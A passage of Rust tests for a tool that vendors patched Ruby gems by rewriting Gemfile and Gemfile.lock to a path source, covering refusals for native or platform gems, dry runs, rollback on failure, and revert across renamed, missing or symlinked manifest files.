                "{gemfile:?}"
            );
        }
    }

    /// #2091: a refusal that another mode does not share says so. `detail`
    /// names `--mode <m>` for exactly the modes in `modes`, so it never
    /// sends the user to a mode that refuses the gem as well.
    fn assert_names_other_modes(detail: &str, modes: &[&str]) {
        for mode in ["hosted", "agent"] {
            let named = detail.contains(&format!("`--mode {mode}`"));
            assert_eq!(
                named,
                modes.contains(&mode),
                "`--mode {mode}` named={named}: {detail}"
            );
        }
    }

    #[tokio::test]
    async fn test_refuses_native_extensions() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let spec = installed
            .parent()
            .unwrap()
            .parent()
            .unwrap()
            .join("specifications/rack-3.2.6.gemspec");
        tokio::fs::write(
            &spec,
            "Gem::Specification.new do |s|\n  s.name = \"rack\"\n  # not this: extensions_dir = \"x\"\n  s.extensions = [\"ext/rack/extconf.rb\"]\nend\n",
        )
        .await
        .unwrap();

        let (code, detail) =
            unwrap_refused(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert_eq!(code, "native_extensions_unsupported");
        assert!(detail.contains("native extensions"));
        assert_names_other_modes(&detail, &["hosted", "agent"]);
        assert!(!root.join(".socket").exists());
        // Neither file touched.
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_DIRECT
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
    }

    /// #2091 (review): hosted mode refuses a gem whose declaration picks
    /// its source, so the native-extension remedy names agent mode alone
    /// for it.
    #[tokio::test]
    async fn test_native_extension_remedy_skips_hosted_for_a_source_selecting_declaration() {
        for gemfile in [
            "source \"https://rubygems.org\"\n\nsource \"https://gems.example\" do\n  gem \"rack\", \"~> 3.1\"\nend\n",
            "source \"https://rubygems.org\"\n\ngem \"rack\", git: \"https://git.example/rack.git\"\n",
            "source \"https://rubygems.org\"\n\ngem \"rack\", \"~> 3.1\", :source => \"https://gems.example\"\n",
        ] {
            let (_tmp, root, installed, blobs, record) = fixture(gemfile, LOCK_DIRECT).await;
            let spec = installed
                .parent()
                .unwrap()
                .parent()
                .unwrap()
                .join("specifications/rack-3.2.6.gemspec");
            tokio::fs::write(
                &spec,
                "Gem::Specification.new do |s|\n  s.name = \"rack\"\n  s.extensions = [\"ext/rack/extconf.rb\"]\nend\n",
            )
            .await
            .unwrap();
            let (code, detail) =
                unwrap_refused(run_vendor(&root, &blobs, &installed, &record, false).await);
            assert_eq!(code, "native_extensions_unsupported", "{gemfile:?}");
            assert_names_other_modes(&detail, &["agent"]);
        }
    }

    #[test]
    fn declaration_selects_source_reads_blocks_and_options() {
        for (gemfile, want) in [
            ("gem \"rack\"\n", false),
            ("gem \"rack\", \"~> 3.1\", require: false, group: :test\n", false),
            ("group :test do\n  gem \"rack\"\nend\n", false),
            // Another gem's source is not this gem's.
            ("gem \"puma\", git: \"https://git.example/puma.git\"\ngem \"rack\"\n", false),
            ("gem \"rack\" # path: \"../rack\"\n", false),
            ("gem \"rack\", path: \"../rack\"\n", true),
            ("gem \"rack\", github: \"rack/rack\"\r\n", true),
            ("gem \"rack\", :git => \"https://git.example/rack.git\"\n", true),
            ("gem \"rack\", source: \"https://gems.example\"\n", true),
            // Hosted mode refuses every source key, not only the built-in ones.
            ("gem \"rack\", gitlab: \"rack/rack\"\n", true),
            ("gem \"rack\", \"~> 3.1\", forge: \"rack/rack\"\n", true),
            ("path \"components\" do\n  gem \"rack\"\nend\n", true),
            (
                "group :test do\n  source \"https://gems.example\" do\n    gem \"rack\"\n  end\nend\n",
                true,
            ),
        ] {
            assert_eq!(declaration_selects_source(gemfile, "rack"), want, "{gemfile:?}");
        }
    }

    #[tokio::test]
    async fn test_refuses_platform_suffixed_dir() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        // Simulate a precompiled platform install: rack-3.2.6-x86_64-linux.
        let platform_dir = installed.parent().unwrap().join("rack-3.2.6-x86_64-linux");
        tokio::fs::rename(&installed, &platform_dir).await.unwrap();

        let (code, detail) =
            unwrap_refused(run_vendor(&root, &blobs, &platform_dir, &record, false).await);
        assert_eq!(code, "platform_gem_unsupported");
        // Hosted mode refuses a precompiled build too, so it is not named.
        assert_names_other_modes(&detail, &["agent"]);
        assert!(!root.join(".socket").exists());
    }

    /// Fail-closed allowlist: an install dir whose name is neither the
    /// `<name>-<version>` leaf nor the legacy `gem` staging dir is refused —
    /// even though it is NOT a `<leaf>-<platform>` suffix, so a suffix-only
    /// check would admit it. Only the two legitimate dir names may pass.
    #[tokio::test]
    async fn test_refuses_unexpected_install_dir_name() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        // A wholly-unexpected dir name: not `rack-3.2.6`, not `gem`, and not a
        // `rack-3.2.6-<suffix>` platform build.
        let odd_dir = installed.parent().unwrap().join("random-unrelated");
        tokio::fs::rename(&installed, &odd_dir).await.unwrap();

        let (code, detail) =
            unwrap_refused(run_vendor(&root, &blobs, &odd_dir, &record, false).await);
        assert_eq!(code, "platform_gem_unsupported");
        assert_names_other_modes(&detail, &["agent"]);
        assert!(!root.join(".socket").exists());
    }

    /// A native `?platform=` qualifier (e.g. `x86_64-linux`) is refused as a
    /// platform-specific build EVEN when the resolved install dir is the clean
    /// portable leaf — the purl qualifier is the authoritative signal.
    #[tokio::test]
    async fn test_refuses_native_platform_qualifier() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        // installed dir is the pristine `rack-3.2.6` leaf; only the purl says
        // this is a native build.
        let purl = "pkg:gem/rack@3.2.6?platform=x86_64-linux";
        let (code, detail) =
            unwrap_refused(run_vendor_purl(purl, &root, &blobs, &installed, &record, false).await);
        assert_eq!(code, "platform_gem_unsupported");
        assert!(
            detail.contains("x86_64-linux"),
            "refusal names the offending platform: {detail}"
        );
        assert_names_other_modes(&detail, &["agent"]);
        assert!(!root.join(".socket").exists(), "refusal must write nothing");
    }

    /// A pure-ruby gem in the legacy `gem` staging dir (still admitted, though
    /// a server download now stages at `<name>-<version>`) vendors
    /// with the purl's `?platform=ruby` (the portable default) — the staging
    /// dir name is not a platform signal.
    #[tokio::test]
    async fn test_platform_ruby_gem_from_autofetch_staging_dir_vendors() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        // Rename the install dir to the legacy `gem` staging leaf. The
        // sibling `specifications/rack-3.2.6.gemspec` (needed by the local
        // build) is derived from installed_dir.parent().parent(),
        // so keeping the dir under the same gem_home preserves it.
        let staged = installed.parent().unwrap().join("gem");
        tokio::fs::rename(&installed, &staged).await.unwrap();

        let purl = "pkg:gem/rack@3.2.6?platform=ruby";
        let (result, _entry, _w) =
            unwrap_done(run_vendor_purl(purl, &root, &blobs, &staged, &record, false).await);
        assert!(
            result.success,
            "pure-ruby (?platform=ruby) gem from an auto-fetch `gem` staging dir must vendor: {:?}",
            result.error
        );
        // The patched copy landed under the leaf, not the staging dir name.
        let copy = root.join(copy_rel());
        assert_eq!(
            tokio::fs::read(copy.join("lib/rack.rb")).await.unwrap(),
            PATCHED
        );
    }

    #[tokio::test]
    async fn test_refuses_unparseable_declaration() {
        // (a) indented inside a group block
        let grouped =
            "source \"https://rubygems.org\"\n\ngroup :test do\n  gem \"rack\", \"~> 3.1\"\nend\n";
        let (_tmp, root, installed, blobs, record) = fixture(grouped, LOCK_DIRECT).await;
        let (code, detail) =
            unwrap_refused(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert_eq!(code, "gemfile_declaration_not_editable");
        assert!(detail.contains("indented"), "{detail}");
        // #2091: both ways out are named, the first with the block's option.
        assert!(
            detail.contains("move it to the top level with the option `group: :test`"),
            "names the top-level `group:` form: {detail}"
        );
        assert_names_other_modes(&detail, &["hosted"]);
        assert!(!root.join(".socket").exists());
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            grouped
        );

        // (b) multi-line declaration (trailing comma continuation)
        let multiline = "source \"https://rubygems.org\"\n\ngem \"rack\",\n  \"~> 3.1\"\n";
        let (_tmp2, root2, installed2, blobs2, record2) = fixture(multiline, LOCK_DIRECT).await;
        let (code, detail) =
            unwrap_refused(run_vendor(&root2, &blobs2, &installed2, &record2, false).await);
        assert_eq!(code, "gemfile_declaration_not_editable");
        assert!(detail.contains("continues"), "{detail}");

        // (c) already path-sourced (a previous run / a user fork)
        let pathed = "source \"https://rubygems.org\"\n\ngem \"rack\", path: \"../rack-fork\"\n";
        let (_tmp3, root3, installed3, blobs3, record3) = fixture(pathed, LOCK_DIRECT).await;
        let (code, detail) =
            unwrap_refused(run_vendor(&root3, &blobs3, &installed3, &record3, false).await);
        assert_eq!(code, "gemfile_declaration_not_editable");
        assert!(detail.contains("path:"), "{detail}");
    }

    /// #1761: a dry run raises the same declaration refusal as the wet run,
    /// so a `vendor` eject preview does not report a refused gem as planned.
    #[tokio::test]
    async fn test_dry_run_previews_declaration_refusal() {
        let grouped =
            "source \"https://rubygems.org\"\n\ngroup :test do\n  gem \"rack\", \"~> 3.1\"\nend\n";
        for dry_run in [true, false] {
            let (_tmp, root, installed, blobs, record) = fixture(grouped, LOCK_DIRECT).await;
            let (code, detail) =
                unwrap_refused(run_vendor(&root, &blobs, &installed, &record, dry_run).await);
            assert_eq!(
                code, "gemfile_declaration_not_editable",
                "dry_run={dry_run}"
            );
            assert!(detail.contains("indented"), "dry_run={dry_run}: {detail}");
            assert!(!root.join(".socket").exists(), "dry_run={dry_run}");
        }
    }

    /// SECURITY: a traversal uuid (tampered manifest) must be refused before
    /// any disk access.
    #[tokio::test]
    async fn test_refuses_traversal_uuid() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let mut bad = record.clone();
        bad.uuid = "../../escape".to_string();

        let (code, _d) = unwrap_refused(run_vendor(&root, &blobs, &installed, &bad, false).await);
        assert_eq!(code, "unsafe_coordinates");
        assert!(!root.join(".socket").exists());
        assert!(!root.parent().unwrap().join("escape").exists());
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_DIRECT
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
    }

    #[tokio::test]
    async fn test_empty_gem_specs_stanza_kept() {
        // The vendored gem is the ONLY entry: the GEM section must keep its
        // empty `specs:` stanza (that is the form bundler regenerates).
        let gemfile = "source \"https://rubygems.org\"\n\ngem \"rack\", \"~> 3.1\"\n";
        let lock = "GEM\n  remote: https://rubygems.org/\n  specs:\n    rack (3.2.6)\n\nPLATFORMS\n  ruby\n\nDEPENDENCIES\n  rack (~> 3.1)\n\nBUNDLED WITH\n   2.5.22\n";
        let (_tmp, root, installed, blobs, record) = fixture(gemfile, lock).await;

        let (result, _e, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success, "{:?}", result.error);
        let new_lock = tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
            .await
            .unwrap();
        assert_eq!(
            new_lock,
            format!(
                "PATH\n  remote: {rel}\n  specs:\n    rack (3.2.6)\n\nGEM\n  remote: https://rubygems.org/\n  specs:\n\nPLATFORMS\n  ruby\n\nDEPENDENCIES\n  rack (= 3.2.6)!\n\nBUNDLED WITH\n   2.5.22\n",
                rel = copy_rel()
            )
        );
    }

    #[tokio::test]
    async fn test_idempotent_rerun_in_sync() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;

        let (r1, e1, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success);
        assert!(e1.is_some());
        let gemfile1 = tokio::fs::read(root.join(GEMFILE)).await.unwrap();
        let lock1 = tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap();

        let (r2, e2, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(r2.success);
        assert!(r2.files_patched.is_empty(), "in-sync rerun patches nothing");
        assert!(
            r2.files_verified
                .iter()
                .all(|v| v.status == VerifyStatus::AlreadyPatched),
            "synthesized AlreadyPatched: {:?}",
            r2.files_verified
        );
        assert!(
            e2.is_none(),
            "hot path must not re-record (would clobber the originals in the ledger)"
        );
        assert_eq!(tokio::fs::read(root.join(GEMFILE)).await.unwrap(), gemfile1);
        assert_eq!(
            tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap(),
            lock1
        );
    }

    /// Wired Gemfile+lock with a deleted committed copy: the artifact (and
    /// its stub gemspec) is rebuilt, the pair stays byte-identical, no entry.
    #[tokio::test]
    async fn test_wired_missing_copy_rebuilds_artifact_only() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;

        let (r1, e1, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success);
        assert!(e1.is_some());
        let gemfile1 = tokio::fs::read(root.join(GEMFILE)).await.unwrap();
        let lock1 = tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap();
        let copy_root = root.join(format!(".socket/vendor/gem/{UUID}/rack-3.2.6"));
        assert!(copy_root.exists());

        crate::patch::copy_tree::remove_tree(&copy_root)
            .await
            .unwrap();

        let (r2, e2, w2) = unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(r2.success, "{:?}", r2.error);
        // Artifact-only rebuild: a refreshed fingerprint with NO wiring of
        // its own (re-recording the live pair edit as `original` would
        // break --revert; the caller carries the first run's records).
        let e2 = e2.expect("the rebuild refreshes the ledger fingerprint");
        assert!(
            e2.wiring.is_empty(),
            "no re-recorded wiring: {:?}",
            e2.wiring
        );
        assert!(
            e2.artifact.file_inventory.is_some(),
            "rebuilt tree inventoried"
        );
        assert!(
            w2.iter().any(|w| w.code == "vendor_artifact_rebuilt"),
            "rebuild is surfaced: {w2:?}"
        );
        assert!(
            copy_root.join("rack.gemspec").exists(),
            "stub gemspec regenerated with the rebuilt copy"
        );
        assert_eq!(tokio::fs::read(root.join(GEMFILE)).await.unwrap(), gemfile1);
        assert_eq!(
            tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap(),
            lock1
        );
    }

    #[tokio::test]
    async fn test_dry_run_writes_nothing() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;

        let (result, entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, true).await);
        assert!(result.success, "{:?}", result.error);
        assert!(entry.is_none(), "dry run records nothing");
        assert!(!root.join(".socket").exists(), "no copy created");
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_DIRECT
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
    }

    #[tokio::test]
    async fn test_unwind_on_lock_edit_failure() {
        // The lock lists rack@3.2.6 under two sources, which the lock edit
        // refuses to guess between: it fails AFTER the Gemfile was
        // rewritten, so vendor must unwind the Gemfile to its original
        // bytes and drop the copy.
        let lock = format!(
            "GEM\n  remote: https://gems.example.com/\n  specs:\n    rack (3.2.6)\n\n{LOCK_DIRECT}"
        );
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, &lock).await;

        let (result, entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(!result.success);
        assert!(result
            .error
            .as_deref()
            .unwrap_or("")
            .contains("Gemfile.lock"));
        assert!(entry.is_none());
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_DIRECT,
            "Gemfile unwound to its original bytes"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            lock,
            "lock untouched"
        );
        assert!(
            !root.join(format!(".socket/vendor/gem/{UUID}")).exists(),
            "half-built copy removed"
        );
    }

    /// #2075: the installed rack 3.2.6 is a version the lock doesn't
    /// resolve (it resolves 3.1.0; another project put 3.2.6 in the shared
    /// gem home). There is no entry to move into a PATH section, so the
    /// gem is refused as the skip `vendor_gem_version_not_locked`, dry run
    /// or not, with nothing written. It used to fail the lock edit.
    #[tokio::test]
    async fn version_the_lock_does_not_resolve_is_refused_untouched() {
        let lock = LOCK_DIRECT.replace("    rack (3.2.6)", "    rack (3.1.0)");
        for (lock, dry_run) in [
            (lock.clone(), false),
            (lock.clone(), true),
            (lock.replace('\n', "\r\n"), false),
        ] {
            let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, &lock).await;
            let (code, detail) =
                unwrap_refused(run_vendor(&root, &blobs, &installed, &record, dry_run).await);
            assert_eq!(code, GEM_VERSION_NOT_LOCKED);
            assert!(
                detail.contains("Gemfile.lock does not resolve rack 3.2.6"),
                "{detail}"
            );
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                GEMFILE_DIRECT
            );
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                    .await
                    .unwrap(),
                lock
            );
            assert!(!root.join(".socket/vendor").exists());
        }
    }

    #[tokio::test]
    async fn test_revert_round_trip_direct() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;

        let (result, entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success);
        let entry = entry.unwrap();

        let outcome = revert_gem(&entry, &root, false).await;
        assert!(outcome.success, "{:?}", outcome.error);
        assert!(
            !outcome
                .warnings
                .iter()
                .any(|w| w.code == "vendor_lock_entry_drifted"),
            "clean revert must not report drift: {:?}",
            outcome.warnings
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_DIRECT,
            "Gemfile byte-identical to the fixture"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT,
            "lock byte-identical to the fixture"
        );
        assert!(
            !root.join(format!(".socket/vendor/gem/{UUID}")).exists(),
            "uuid dir removed"
        );
    }

    #[tokio::test]
    async fn revert_follows_the_pair_renamed_to_gems_rb() {
        let lock = LOCK_DIRECT.replace('\n', "\r\n");
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, &lock).await;
        let (_, entry, _) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        let entry = entry.unwrap();
        let copy = root.join(format!(".socket/vendor/gem/{UUID}"));
        for (from, to) in [(GEMFILE, "gems.rb"), (GEMFILE_LOCK, "gems.locked")] {
            std::fs::rename(root.join(from), root.join(to)).unwrap();
        }
        let read = |file: &str| std::fs::read_to_string(root.join(file)).unwrap();
        let before = (read("gems.rb"), read("gems.locked"));
        assert!(revert_gem(&entry, &root, true).await.success);
        assert_eq!((read("gems.rb"), read("gems.locked")), before);
        assert!(copy.exists());
        let outcome = revert_gem(&entry, &root, false).await;
        assert!(outcome.success, "{:?}", outcome.error);
        assert!(outcome.warnings.is_empty(), "{:?}", outcome.warnings);
        assert_eq!(read("gems.rb"), GEMFILE_DIRECT);
        assert_eq!(read("gems.locked"), lock);
        assert!(!copy.exists());
        assert!(!root.join(GEMFILE).exists());
        assert!(!root.join(GEMFILE_LOCK).exists());
    }

    #[tokio::test]
    async fn revert_refuses_two_wired_pairs_even_when_the_wiring_is_split() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let (_, entry, _) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        let entry = entry.unwrap();
        let read = |file: &str| std::fs::read_to_string(root.join(file)).unwrap();
        let before = (read(GEMFILE), read(GEMFILE_LOCK));
        std::fs::copy(root.join(GEMFILE), root.join("gems.rb")).unwrap();
        std::fs::copy(root.join(GEMFILE_LOCK), root.join("gems.locked")).unwrap();
        let copy = root.join(format!(".socket/vendor/gem/{UUID}"));
        let outcome = revert_gem(&entry, &root, false).await;
        assert!(!outcome.success);
        assert!(copy.exists());
        assert_eq!((read(GEMFILE), read(GEMFILE_LOCK)), before);
        assert_eq!((read("gems.rb"), read("gems.locked")), before);
        for name in [GEMFILE, "gems.locked"] {
            std::fs::remove_file(root.join(name)).unwrap();
        }
        assert!(!revert_gem(&entry, &root, false).await.success);
        assert!(copy.exists());
        assert_eq!(read("gems.rb"), before.0);
        assert_eq!(read(GEMFILE_LOCK), before.1);
    }

    #[tokio::test]
    async fn revert_restores_a_single_surviving_wired_file() {
        for moved in [false, true] {
            for missing_lock in [false, true] {
                let (_tmp, root, entry) = vendored_pair_for_revert().await;
                let (manifest, lock, other_lock) = if moved {
                    std::fs::rename(root.join(GEMFILE), root.join("gems.rb")).unwrap();
                    std::fs::rename(root.join(GEMFILE_LOCK), root.join("gems.locked")).unwrap();
                    ("gems.rb", "gems.locked", GEMFILE_LOCK)
                } else {
                    (GEMFILE, GEMFILE_LOCK, "gems.locked")
                };
                let (missing, survivor, expected) = if missing_lock {
                    (lock, manifest, GEMFILE_DIRECT)
                } else {
                    (manifest, lock, LOCK_DIRECT)
                };
                std::fs::remove_file(root.join(missing)).unwrap();
                std::fs::write(root.join(other_lock), LOCK_DIRECT).unwrap();
                let read = |file: &str| std::fs::read_to_string(root.join(file)).unwrap();
                let before = read(survivor);
                for dry_run in [true, false] {
                    let out = revert_gem(&entry, &root, dry_run).await;
                    assert!(out.success && !out.kept_artifact, "{out:?}");
                    assert!(
                        out.warnings
                            .iter()
                            .any(|w| w.code == "vendor_lockfile_missing"
                                && w.detail.starts_with(missing)),
                        "{out:?}"
                    );
                    assert!(!root.join(missing).exists());
                    assert_eq!(read(other_lock), LOCK_DIRECT);
                    assert_eq!(read(survivor), if dry_run { &before } else { expected });
                    assert_eq!(root.join(copy_rel()).exists(), dry_run);
                }
            }
        }
    }

    #[tokio::test]
    async fn revert_leaves_the_inactive_wired_pair_alone() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let (_, entry, _) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        let entry = entry.unwrap();
        let read = |file: &str| std::fs::read_to_string(root.join(file)).unwrap();
        let before = (read(GEMFILE), read(GEMFILE_LOCK));
        std::fs::write(root.join("gems.rb"), GEMFILE_DIRECT).unwrap();
        std::fs::write(root.join("gems.locked"), LOCK_DIRECT).unwrap();
        std::fs::create_dir_all(root.join(".bundle")).unwrap();
        std::fs::write(
            root.join(".bundle/config"),
            "---\nBUNDLE_GEMFILE: gems.rb\n",
        )
        .unwrap();
        for dry_run in [true, false] {
            let out = revert_gem(&entry, &root, dry_run).await;
            assert!(out.success, "{out:?}");
            if !dry_run {
                assert!(out.kept_for_residual_reference(), "{out:?}");
            }
            assert_eq!((read(GEMFILE), read(GEMFILE_LOCK)), before);
            assert_eq!(read("gems.rb"), GEMFILE_DIRECT);
            assert_eq!(read("gems.locked"), LOCK_DIRECT);
            assert!(root.join(copy_rel()).exists());
        }
    }

    #[tokio::test]
    async fn revert_restores_the_selected_pair_and_keeps_another_pairs_copy() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let (_, entry, _) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        let entry = entry.unwrap();
        let read = |file: &str| std::fs::read_to_string(root.join(file)).unwrap();
        let before = (read(GEMFILE), read(GEMFILE_LOCK));
        std::fs::copy(root.join(GEMFILE), root.join("gems.rb")).unwrap();
        std::fs::copy(root.join(GEMFILE_LOCK), root.join("gems.locked")).unwrap();
        std::fs::create_dir_all(root.join(".bundle")).unwrap();
        std::fs::write(
            root.join(".bundle/config"),
            "---\nBUNDLE_GEMFILE: \"Gemfile\"\n",
        )
        .unwrap();
        let out = revert_gem(&entry, &root, false).await;
        assert!(out.success && out.kept_for_residual_reference(), "{out:?}");
        assert_eq!(read(GEMFILE), GEMFILE_DIRECT);
        assert_eq!(read(GEMFILE_LOCK), LOCK_DIRECT);
        assert_eq!((read("gems.rb"), read("gems.locked")), before);
        assert!(root.join(copy_rel()).exists());
        let retry = revert_gem(&entry, &root, false).await;
        assert!(
            retry.success && retry.kept_for_residual_reference(),
            "{retry:?}"
        );
        assert_eq!((read("gems.rb"), read("gems.locked")), before);
        assert!(root.join(copy_rel()).exists());
        std::fs::remove_file(root.join("gems.rb")).unwrap();
        std::fs::remove_file(root.join("gems.locked")).unwrap();
        let last = revert_gem(&entry, &root, false).await;
        assert!(last.success && !last.kept_artifact, "{last:?}");
        assert!(!root.join(copy_rel()).exists());
    }

    #[tokio::test]
    async fn revert_keeps_an_unreadable_secondary_lock_and_restores_the_wired_pair() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let (_, entry, _) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        std::fs::write(root.join("gems.locked"), [0xff]).unwrap();
        let entry = entry.unwrap();
        let preview = revert_gem(&entry, &root, true).await;
        assert!(preview.success);
        std::fs::write(root.join("gems.rb"), GEMFILE_DIRECT).unwrap();
        let out = revert_gem(&entry, &root, false).await;
        assert!(out.success && out.kept_for_residual_reference(), "{out:?}");
        assert_eq!(
            std::fs::read_to_string(root.join(GEMFILE)).unwrap(),
            GEMFILE_DIRECT
        );
        assert_eq!(
            std::fs::read_to_string(root.join(GEMFILE_LOCK)).unwrap(),
            LOCK_DIRECT
        );
        assert_eq!(std::fs::read(root.join("gems.locked")).unwrap(), [0xff]);
        assert!(
            out.warnings.iter().any(|warning| warning.code
                == crate::vendor::RESIDUAL_REFERENCE_CODE
                && warning.detail.contains("unreadable gems.locked")),
            "{out:?}"
        );
        assert!(root.join(copy_rel()).exists());
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn revert_refuses_a_renamed_symlink_before_changing_either_file() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let (_, entry, _) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        let entry = entry.unwrap();
        std::fs::rename(root.join(GEMFILE), root.join("gems.rb")).unwrap();
        std::fs::rename(root.join(GEMFILE_LOCK), root.join("real.lock")).unwrap();
        std::os::unix::fs::symlink("real.lock", root.join("gems.locked")).unwrap();
        let read = |name: &str| std::fs::read(root.join(name)).unwrap();
        let before = (read("gems.rb"), read("real.lock"));
        for dry_run in [true, false] {
            let out = revert_gem(&entry, &root, dry_run).await;
            assert!(!out.success && out.error.unwrap().contains("gems.locked"));
            assert!(root.join("gems.locked").is_symlink());
            assert_eq!((read("gems.rb"), read("real.lock")), before);
            assert!(root.join(copy_rel()).exists());
        }
    }

    async fn vendored_pair_for_revert() -> (tempfile::TempDir, PathBuf, VendorEntry) {
        let (tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let (_, entry, _) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        (tmp, root, entry.unwrap())
    }

    #[tokio::test]
    async fn revert_selects_the_only_wired_twin_without_a_configured_pair() {
        for moved in [false, true] {
            let (_tmp, root, entry) = vendored_pair_for_revert().await;
            for (original, twin, clean) in [
                (GEMFILE, "gems.rb", GEMFILE_DIRECT),
                (GEMFILE_LOCK, "gems.locked", LOCK_DIRECT),
            ] {
                if moved {
                    std::fs::rename(root.join(original), root.join(twin)).unwrap();
                }
                std::fs::write(root.join(if moved { original } else { twin }), clean).unwrap();
            }
            let read = |name: &str| std::fs::read_to_string(root.join(name)).unwrap();
            let pair = || {
                [
                    read(GEMFILE),
                    read(GEMFILE_LOCK),
                    read("gems.rb"),
                    read("gems.locked"),
                ]
            };
            let before = pair();
            let preview = revert_gem(&entry, &root, true).await;
            assert!(
                preview.success && preview.warnings.is_empty(),
                "{preview:?}"
            );
            assert_eq!(pair(), before);
            assert!(root.join(copy_rel()).exists());
            let outcome = revert_gem(&entry, &root, false).await;
            assert!(
                outcome.success && outcome.warnings.is_empty(),
                "{outcome:?}"
            );
            assert_eq!(
                pair(),
                [GEMFILE_DIRECT, LOCK_DIRECT, GEMFILE_DIRECT, LOCK_DIRECT]
            );
            assert!(!root.join(copy_rel()).exists());
        }
    }

    #[tokio::test]
    async fn revert_does_not_guess_when_bundler_selects_a_third_manifest() {
        let (_tmp, root, entry) = vendored_pair_for_revert().await;
        let wired = std::fs::read(root.join(GEMFILE)).unwrap();
        let lock = std::fs::read(root.join(GEMFILE_LOCK)).unwrap();
        std::fs::write(root.join("custom.rb"), &wired).unwrap();
        std::fs::write(root.join("custom.lock"), &lock).unwrap();
        std::fs::create_dir_all(root.join(".bundle")).unwrap();
        for twin in [false, true] {
            if twin {
                std::fs::write(root.join("gems.rb"), GEMFILE_DIRECT).unwrap();
                std::fs::write(root.join("gems.locked"), LOCK_DIRECT).unwrap();
            }
            for config in [
                "BUNDLE_GEMFILE: custom.rb\n",
                "BUNDLE_LOCKFILE: custom.lock\n",
            ] {
                std::fs::write(root.join(".bundle/config"), config).unwrap();
                let outcome = revert_gem(&entry, &root, false).await;
                assert!(!outcome.success, "{config}: {outcome:?}");
                assert_eq!(std::fs::read(root.join(GEMFILE)).unwrap(), wired);
                assert_eq!(std::fs::read(root.join(GEMFILE_LOCK)).unwrap(), lock);
                assert_eq!(std::fs::read(root.join("custom.rb")).unwrap(), wired);
                assert_eq!(std::fs::read(root.join("custom.lock")).unwrap(), lock);
